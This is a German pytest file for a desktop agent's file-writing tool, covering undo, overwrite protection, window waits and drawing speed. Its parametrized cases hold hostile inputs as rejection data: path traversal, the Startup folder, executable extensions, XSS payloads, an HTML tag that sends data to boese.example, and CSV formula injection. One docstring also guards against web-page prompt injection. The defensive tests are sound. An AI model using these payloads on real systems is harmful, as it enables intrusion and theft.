"""Tempo, 24.12.2026: Textdateien in einem Schritt, Strich um Strich ohne Pause, und kein Warten auf ein Fenster, das nicht kommt."""
import os
import sys
from pathlib import Path
from types import SimpleNamespace as N

import pytest

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))
sys.path.insert(0, str(Path(__file__).resolve().parent))
import attrappen as at  # noqa: E402
import dateien_attrappe as da  # noqa: E402
from dirigent import dateien, tempo, werkzeuge  # noqa: E402
from dirigent.dateien import Buch, Dateien, Nein  # noqa: E402
from dirigent.pfoertner import Lage  # noqa: E402

from test_abo_tempo import antwortet, beginne, bilder, buendel, ruft, zu_ende  # noqa: E402
from test_alltag import bau, karten, sagen  # noqa: E402,F401
from test_dateien import pc  # noqa: E402,F401
from test_voraus import bau as abo_bau  # noqa: E402,F401
from test_voraus import ereignisse, fertig  # noqa: E402,F401

LISTE = "Die grössten Städte\n\n1. Zürich\n2. Genf\n"


@pytest.fixture
def d(tmp_path):
    """Nur die Dateien, ohne das übrige Programm."""
    x = Dateien(None, da.Nachgebaut(tmp_path / "heim"), Buch(tmp_path / "buch.jsonl"))
    x.desktop, x.korb = tmp_path / "heim" / "Desktop", x.platte.korb
    return x


def schreib(d, name="Städte", text=LISTE, ort="Desktop"):
    return d.tu(ort, schreiben={"name": name, "text": text})


def im_korb(d): return [p.read_bytes() for p in d.korb.glob("$R*")] if d.korb.is_dir() else []


# -- 1. Eine Textdatei ist ein Aufruf --------------------------------------------------------------------------------------------------------
def test_schreib_das_in_eine_txt_ein_aufruf_ohne_karte_ohne_editor(pc):  # noqa: F811
    """Am 24.12. um 16:31 waren es zehn Handgriffe durch den Editor und den Speichern-Dialog, 63 s."""
    d = pc()
    auf = []
    d.werkzeuge.dateien.oeffner = lambda p: auf.append(os.path.basename(p)) or True
    d.claude.antworten = [at.antwort(at.ruf("dateien", ort="Desktop", schreiben={"name": "Städte.txt", "text": LISTE}, fertig=True))]
    sagen(d, "Morph, schreib mir die grössten Städte in eine TXT auf den Desktop", taste=False)
    assert (d.desktop / "Städte.txt").read_bytes() == LISTE.replace("\n", "\r\n").encode() and auf == ["Städte.txt"]
    assert not karten(d) and d.haende.taten() == [] and len(d.claude.auftraege) == 1  # keine zweite Runde, nur um "fertig" zu sagen
    assert d.mund.gesagt == ["«Städte» liegt auf dem Desktop."]
    z = next(z for z in d.protokoll.zeilen if z["ereignis"] == "dateien")
    assert z["art"] == "schreiben" and "Städte" not in repr([z for z in d.protokoll.zeilen if z["ereignis"] in ("dateien", "aufruf")])
    sagen(d, "Morph, mach das rückgängig", taste=False)
    assert not (d.desktop / "Städte.txt").exists() and len(d.claude.auftraege) == 1 and "Papierkorb" in d.mund.gesagt[-1]
    assert da.inhalt(d.desktop) == d.vorher


def test_kommt_der_auftrag_nicht_von_ihm_fragt_eine_karte(pc):  # noqa: F811
    d = pc()
    d.werkzeuge.dateien.von_ihm = lambda: False
    d.werkzeuge.freigabe = at.Freigabe(False)
    with pytest.raises(werkzeuge.FalscheEingabe):
        d.werkzeuge._w_dateien("Desktop", schreiben={"name": "a", "text": "b"})
    assert d.werkzeuge.freigabe.fragen + d.werkzeuge.freigabe.countdowns and not (d.desktop / "a.txt").exists()


def test_nie_ueber_eine_fremde_datei(d):
    d.desktop.joinpath("Städte.txt").write_text("von ihm")
    assert "Städte (2).txt" in schreib(d) and d.desktop.joinpath("Städte.txt").read_text() == "von ihm"
    assert "Städte (2)" in d.schluss and not im_korb(d)


def test_dieselbe_nochmals_ersetzt_die_eigene_und_zurueck_nimmt_alles_zurueck(d):
    schreib(d)
    schreib(d, text="kürzer")
    assert sorted(p.name for p in d.desktop.iterdir()) == ["Städte.txt"] and d.desktop.joinpath("Städte.txt").read_text() == "kürzer\n"
    assert im_korb(d) == [LISTE.replace("\n", "\r\n").encode()] and d.schluss == "«Städte» liegt auf dem Desktop."
    d.tu(zurueck=True)
    assert list(d.desktop.iterdir()) == [] and len(im_korb(d)) == 2


def test_was_er_inzwischen_selbst_aenderte_bleibt_immer(d):
    schreib(d)
    p = d.desktop / "Städte.txt"
    p.write_text("seine eigenen Worte dazu")
    schreib(d, text="neu")
    assert p.read_text() == "seine eigenen Worte dazu" and (d.desktop / "Städte (2).txt").exists()
    text = d.tu(zurueck=True)
    assert p.read_text() == "seine eigenen Worte dazu" and not (d.desktop / "Städte (2).txt").exists() and "Blieb liegen" in text


def test_haelt_ein_programm_die_alte_fest_bekommt_die_neue_eine_zahl(d):
    schreib(d, "Zahlen.csv", "a;ä\n1;2")
    d.platte.offen.add("Zahlen.csv")  # Excel
    schreib(d, "Zahlen.csv", "a;b\n3;4")
    assert (d.desktop / "Zahlen.csv").read_bytes() == b"\xef\xbb\xbf" + "a;ä\r\n1;2\r\n".encode() and (d.desktop / "Zahlen (2).csv").exists()


@pytest.mark.parametrize("ort, name", [("Desktop", "../../boese.txt"), ("Desktop", "a\\b.txt"), ("Desktop", "start.bat"), ("Desktop", "liste.txt.exe"), ("Desktop", "x.js"), ("Desktop", "x.vbs"), ("Desktop", "x.hta"), ("Desktop", "x.lnk"),
                                       ("Desktop", "x.url"), ("Desktop", "x.reg"), ("Desktop", "CON.txt"), ("Desktop", "desktop.ini"), ("Desktop", ".profil"), ("Desktop", "brief.docx"), ("Desktop", "main.py"), ("Desktop", "a.txt:b"), ("Desktop", ""),
                                       ("Desktop/..", "x"), ("Desktop/gibtsnicht", "x")])
def test_wohin_und_wie_er_nie_schreibt(d, ort, name):
    vorher = da.inhalt(d.desktop.parent)
    with pytest.raises(werkzeuge.FalscheEingabe):
        schreib(d, name, ort=ort)
    assert da.inhalt(d.desktop.parent) == vorher


def test_nur_in_seine_sechs_ordner(d):
    for wo in ("AppData/Roaming/Microsoft/Windows/Start Menu/Programs/Startup", "Morph", "Anderswo"):
        (heim := d.desktop.parent).joinpath(wo).mkdir(parents=True)
        d.von_ihm = lambda: True
        with pytest.raises(werkzeuge.FalscheEingabe):
            schreib(d, ort=str(heim / wo))
        assert not list((heim / wo).iterdir())


@pytest.mark.parametrize("text", ["", "  \n", "Karte 4111 1111 1111 1111, gültig bis 12/28"])
def test_leeres_und_kartennummern_nicht(d, text):
    with pytest.raises(werkzeuge.FalscheEingabe):
        schreib(d, text=text)
    assert not list(d.desktop.iterdir())


@pytest.mark.parametrize("name, text, auf", [
    ("Notiz.txt", "=1+1 https://example.com <script>", True), ("Plan.md", "# Plan", True), ("Seite.html", "<h1>Hallo</h1><style>h1{color:red}</style><p>10 - 3</p>", True), ("Zahlen.csv", "Ort;Zahl\nBern;-3\nGenf;+4", True),
    ("Uhr.html", "<script>setInterval(x,9)</script>", False), ("a.html", "<img src=x onerror=alert(1)>", False), ("a.html", "<IMG\nSRC = '//boese.example/?d=geheim'>", False), ("a.html", "<body background=h\tttps://x.example>", False),
    ("a.html", "<div style='background:u\\72l(//x)'>", False), ("a.html", "<style>@import 'x'</style>", False), ("a.html", "<meta charset=utf-8\nhttp-equiv=refresh content='0;x'>", False), ("a.html", "<svg/onload=x>", False),
    ("a.htm", "<a href=x>x</a>", False), ("Zahlen.csv", "a;=WEBSERVICE(\"http://x.example\")", False), ("Zahlen.csv", "\"=cmd|'/c calc'!A1\"", False), ("Zahlen.tsv", "a\t@SUM(A1)", False)])
def test_auf_geht_nur_was_nichts_tut(pc, name, text, auf):  # noqa: F811
    """Was Claude schreibt, kann eine fremde Seite angestiftet haben. Läuft darin etwas, öffnet es nur der gewohnte Weg mit seiner Karte."""
    d = pc()
    offen = []
    d.werkzeuge.dateien.von_ihm, d.werkzeuge.dateien.oeffner = lambda: True, lambda p: offen.append(p) or True
    antwort, _ = d.werkzeuge._w_dateien("Desktop", schreiben={"name": name, "text": text})
    assert (d.desktop / name).exists() and bool(offen) is auf and ("Geöffnet hat das Programm sie nicht" in antwort) is not auf


def test_bricht_es_ab_steht_keine_halbe_datei_da(d, monkeypatch):
    echt = d.platte.schreibe

    def halb(pfad, inhalt):
        echt(pfad, inhalt[:5])
        raise OSError(28, "voll")
    monkeypatch.setattr(d.platte, "schreibe", halb)
    with pytest.raises(werkzeuge.FalscheEingabe):
        schreib(d)
    assert list(d.desktop.iterdir()) == [] and not d.buch.teile


def test_ein_langer_auftrag_endet_nicht_mit_der_datei(pc):  # noqa: F811
    d = pc()
    d.werkzeuge.dateien.von_ihm = lambda: True
    d.werkzeuge.dauer = N(laeuft=True)
    d.werkzeuge._w_dateien("Desktop", schreiben={"name": "a", "text": "b"})
    assert d.werkzeuge.dateien.schluss == ""


def test_abgeschaltet_weiss_claude_nichts_davon():
    stand = werkzeuge.LISTE_STAND[0]
    try:
        dateien.schreiben_schalten(False)
        assert "schreiben" not in werkzeuge.EIGENE_NAMEN["dateien"]["properties"] and "Textdatei" not in dateien.WERKZEUG["description"] and werkzeuge.LISTE_STAND[0] == stand + 1
        with pytest.raises(werkzeuge.FalscheEingabe):
            werkzeuge.pruefe_schema({"ort": "Desktop", "schreiben": {"name": "a", "text": "b"}}, werkzeuge.EIGENE_NAMEN["dateien"])
    finally:
        dateien.schreiben_schalten(True)
    werkzeuge.pruefe_schema({"ort": "Desktop", "schreiben": {"name": "a", "text": "b"}}, werkzeuge.EIGENE_NAMEN["dateien"])


def test_waehrend_er_einen_langen_text_schreibt_sagt_es_die_blase():
    assert tempo.blase("schreibt:dateien", "low")[0] == "blase.denkt.schreibt" and tempo.blase("schreibt:left_click", "low")[0] != "blase.denkt.schreibt"


# -- 2. Strich um Strich ----------------------------------------------------------------------------------------------------------------------
STRICHE = [("left_click_drag", {"start_coordinate": [10 * i, 10], "coordinate": [10 * i, 90]}) for i in range(1, 6)]


@pytest.mark.parametrize("lage, ruhen", [(Lage("mspaint.exe", "Unbenannt - Paint", "", "pane"), 1), (Lage("explorer.exe", "Downloads", "", "pane"), 5), (Lage("explorer.exe", "Downloads", "a.txt", "listitem"), 5),
                                         (Lage("reaper.exe", "Mix", "Lautstärke", "slider"), 5)])
def test_nur_beim_zeichnen_wartet_er_nicht_nach_jedem_strich(abo_bau, lage, ruhen):  # noqa: F811
    """24.12., 13:32, Paint: 75 Striche, 34.9 s Warten auf Ruhe. Zieht er Dateien, rückt danach die Liste nach: Dort wartet er weiter."""
    def mitten(i, w):
        w.haende.lage_bei = lambda x, y: lage
        w.freigabe.antwort = True
    h, w, p, c, f, aus = buendel(abo_bau, *STRICHE, mitten=mitten)
    assert sum(t[0] == "ziehe" for t in w.haende.taten()) == 5 and w.augen.ruhen == ruhen and bilder(c.ergebnisse[-1]) == 1
    zu_ende(c, f, aus)
    assert ereignisse(p, "tempo")[0]["anfragen"] == 1


# -- 3. Auf ein Fenster warten, das nicht kommt -------------------------------------------------------------------------------------------------
class Uhr:
    def __init__(self): self.t = 100.0
    def __call__(self): return self.t
    def schlafe(self, s): self.t += s


def wartend(folge):
    """folge: ab welcher Sekunde welche Fenster offen sind, das vorderste zuerst."""
    from test_tempo import bau as klein
    w, u = klein(), Uhr()
    w.uhr, w.schlafe = u, u.schlafe
    start = u.t
    w.haende.fenster = lambda: [N(prozess=p, titel=t, hwnd=h, klein=False) for p, t, h in next(f for ab, f in reversed(folge) if u.t - start >= ab)]
    return w, lambda: u.t - start


EDITOR, DIALOG = ("Notepad.exe", "Unbenannt – Editor", 1), ("Notepad.exe", "Save as", 2)


def test_steht_das_fenster_laengst_unter_anderem_namen_da_kommt_er_bald_zurueck():
    """24.12., 16:31: dreimal je rund 8 s auf einen Titel, den es nicht gab, während das Feld für den Namen schon offen war."""
    w, s = wartend([(0, [DIALOG, EDITOR])])
    text = w._w_warte_bis("fenster", titel="Speichern unter", max_s=8)[0][0]["text"]
    assert s() < 2.8 and "«Save as» (Notepad.exe)" in text and "kein Fenster" in text


def test_geht_ein_anderes_auf_noch_frueher():
    w, s = wartend([(0, [EDITOR]), (0.5, [DIALOG, EDITOR])])
    w._w_warte_bis("fenster", titel="Speichern unter")
    assert s() < 2.0


@pytest.mark.parametrize("ab", [0.0, 1.0, 2.3])
def test_was_kommt_wird_wie_bisher_gefunden(ab):
    w, s = wartend([(0, [EDITOR]), (ab, [("Notepad.exe", "Speichern unter", 2), EDITOR])])
    assert "Fenster da" in w._w_warte_bis("fenster", titel="Speichern unter")[0][0]["text"] and s() < ab + 0.3


def test_solange_sich_etwas_tut_wartet_er_bis_zur_grenze():
    """Ein Programm, das lädt: Sein Fenster heisst alle zwei Sekunden anders."""
    w, s = wartend([(0, [EDITOR]), *((i, [EDITOR, ("winword.exe", f"Wird geöffnet {i}", 7)]) for i in (1, 2, 3, 4, 5, 6)), (6.5, [("winword.exe", "Brief - Word", 7), EDITOR])])
    assert "Fenster da" in w._w_warte_bis("fenster", titel="Brief", max_s=8)[0][0]["text"] and 6.4 < s() < 6.9


def test_gesperrte_fenster_nennt_er_nie():
    w, _ = wartend([(0, [("chrome.exe", "PostFinance - Google Chrome", 5), EDITOR])])
    text = w._w_warte_bis("fenster", titel="Speichern unter")[0][0]["text"]
    assert "PostFinance" not in text and "Editor" in text


def test_stopp_waehrend_sie_aufgeht_laesst_sich_trotzdem_zuruecknehmen(pc):  # noqa: F811
    d = pc()

    def stopp(p):
        raise werkzeuge.Gestoppt("Notstopp")
    d.werkzeuge.dateien.von_ihm, d.werkzeuge.dateien.oeffner = lambda: True, stopp
    with pytest.raises(werkzeuge.Gestoppt):
        d.werkzeuge._w_dateien("Desktop", schreiben={"name": "a", "text": "b"})
    assert (d.desktop / "a.txt").exists()
    sagen(d, "Mach das rückgängig")
    assert not (d.desktop / "a.txt").exists()


# -- 4. Sieht das Programm selbst, dass es ging, fragt niemand Claude nochmals -------------------------------------------------------------------
SUCHE, ARTIKEL = "usb-c hub - Brave Search - Brave", "Zwölf Hubs im Test - Brave"


def klick_und_warte(abo_bau, nachher=ARTIKEL, bedingung="seite", fertig_=True, titel=None, nr=True, rufe=("left_click", "warte_bis")):
    h, w, p = abo_bau()
    c, f, aus = beginne(h, "Klick auf den ersten Treffer")
    vorn = [N(prozess="brave.exe", titel=SUCHE, hwnd=1, klein=False)]
    w.haende.fenster, w.haende.lage_vorn = lambda: vorn, lambda: Lage(vorn[0].prozess, vorn[0].titel)
    klick = w.haende.klick
    w.haende.klick = lambda *a: (klick(*a), vorn.__setitem__(slice(None), nachher if isinstance(nachher, list) else [N(prozess="brave.exe", titel=nachher, hwnd=1, klein=False)]))
    ids = antwortet(c, *rufe)
    for name, ruf in zip(rufe, ids):
        ruft(c, ruf if nr else None, name, **({"bedingung": bedingung, "fertig": fertig_, **({"titel": titel} if titel else {})} if name == "warte_bis" else {"coordinate": [10, 10]}))
    f.join(0.3)
    return f, aus, c, p


def test_ein_klick_auf_einen_link_endet_wenn_die_seite_da_ist(abo_bau):  # noqa: F811
    """Gemessen am 24.12.: 52 Aufträge fragten nach dem letzten Handgriff nochmals an, 142 s, im Mittel 2.2 s nur für das Häkchen."""
    f, aus, c, p = klick_und_warte(abo_bau)
    assert fertig(f, aus).text == "OK" and ereignisse(p, "tempo")[0]["eigenes_ende"] is True


def test_ein_neues_fenster_vorn_genuegt_auch(abo_bau):  # noqa: F811
    neu = [N(prozess="Teams.exe", titel="Einstellungen", hwnd=9, klein=False), N(prozess="brave.exe", titel=SUCHE, hwnd=1, klein=False)]
    f, aus, c, p = klick_und_warte(abo_bau, neu, "fenster", titel="Einstellungen")
    assert fertig(f, aus).text == "OK"


@pytest.mark.parametrize("fall", [dict(nachher=SUCHE), dict(nachher="(3) " + SUCHE), dict(nachher="404 Not Found - Brave"), dict(nachher="Just a moment... - Brave"), dict(nachher="Neuer Tab - Brave"), dict(fertig_=False), dict(bedingung="ruhig"),
                                  dict(nachher=[N(prozess="chrome.exe", titel="PostFinance - Google Chrome", hwnd=1, klein=False)]), dict(nr=False), dict(rufe=("warte_bis",)), dict(rufe=("left_click", "zeichne", "warte_bis")),
                                  dict(nachher=[N(prozess="brave.exe", titel=SUCHE, hwnd=1, klein=False), N(prozess="Teams.exe", titel="Einstellungen", hwnd=9, klein=False)], bedingung="fenster", titel="Einstellungen")])
def test_ohne_beweis_sieht_claude_wie_bisher_selbst_nach(abo_bau, fall):  # noqa: F811
    f, aus, c, p = klick_und_warte(abo_bau, **fall)
    assert f.is_alive() and not aus
    c.fertig("Die Seite ging nicht auf.")
    assert fertig(f, aus).text == "Die Seite ging nicht auf." and "eigenes_ende" not in ereignisse(p, "tempo")[0]


def test_eine_karte_fragt_wenn_darin_etwas_laeuft_und_er_sie_sehen_will(pc):  # noqa: F811
    d, auf = pc(), []
    w = d.werkzeuge
    w.dateien.von_ihm, w.dateien.oeffner = lambda: True, lambda p: auf.append(p) or True
    for satz, ja, karte, offen in (("Bau mir eine Stoppuhr als HTML", True, 0, 0), ("Bau mir eine Stoppuhr als HTML und öffne sie", False, 1, 0), ("Bau mir eine Stoppuhr als HTML und öffne sie", True, 1, 1)):
        w.freigabe, w.dateien.satz = at.Freigabe(ja), satz
        w._w_dateien("Desktop", schreiben={"name": "Uhr.html", "text": f"<script>{ja}{len(auf)}</script>"})
        assert (len(w.freigabe.fragen + w.freigabe.countdowns), len(auf)) == (karte, offen), satz


def test_was_im_letzten_auftrag_aufging_beweist_in_diesem_nichts():
    """Die Antworten zählen je Auftrag von eins: Die erste von diesem darf nicht den Anfang der ersten von vorhin nehmen."""
    from test_tempo import bau as klein
    w, u = klein(), Uhr()
    w.uhr, w.schlafe = u, u.schlafe
    vorn = [N(prozess="brave.exe", titel=SUCHE, hwnd=1, klein=False)]
    w.haende.fenster, w.haende.lage_vorn = lambda: vorn, lambda: Lage(vorn[0].prozess, vorn[0].titel)
    warte = at.ruf("warte_bis", bedingung="seite", fertig=True)
    w.antwort_jetzt = 1
    w.runde([at.ruf("left_click", True, coordinate=[10, 10])])
    vorn[0].titel = ARTIKEL
    w.runde([warte])
    assert w.steht
    w.neuer_auftrag()
    w.antwort_jetzt = 1
    w.runde([warte])
    assert not w.steht


def test_raet_er_gleich_vier_titel_hintereinander_wartet_er_nur_einmal():
    """24.12., 16:51: vier Aufrufe in einer Antwort, jeder bis an die Grenze, 29 s."""
    w, s = wartend([(0, [DIALOG, EDITOR])])
    for titel in ("Speichern unter", "Speichern", "Sichern", "Findings"):
        w._w_warte_bis("fenster", titel=titel, max_s=8)
    assert s() < 3.0 and "Fenster da" in w._w_warte_bis("fenster", titel="save as")[0][0]["text"]


def test_ordnete_er_im_selben_auftrag_auch_sagt_er_beides(d):
    (d.desktop / "a.png").write_text("x")
    schreib(d)
    d.tu("Desktop", ordnen=[{"ordner": "Bilder", "was": ["*.png"]}])
    assert d.schluss.startswith("«Städte» liegt auf dem Desktop. ") and "Bilder" in d.schluss
    d.tu(zurueck=True)
    assert [p.name for p in d.desktop.iterdir()] == ["a.png"]
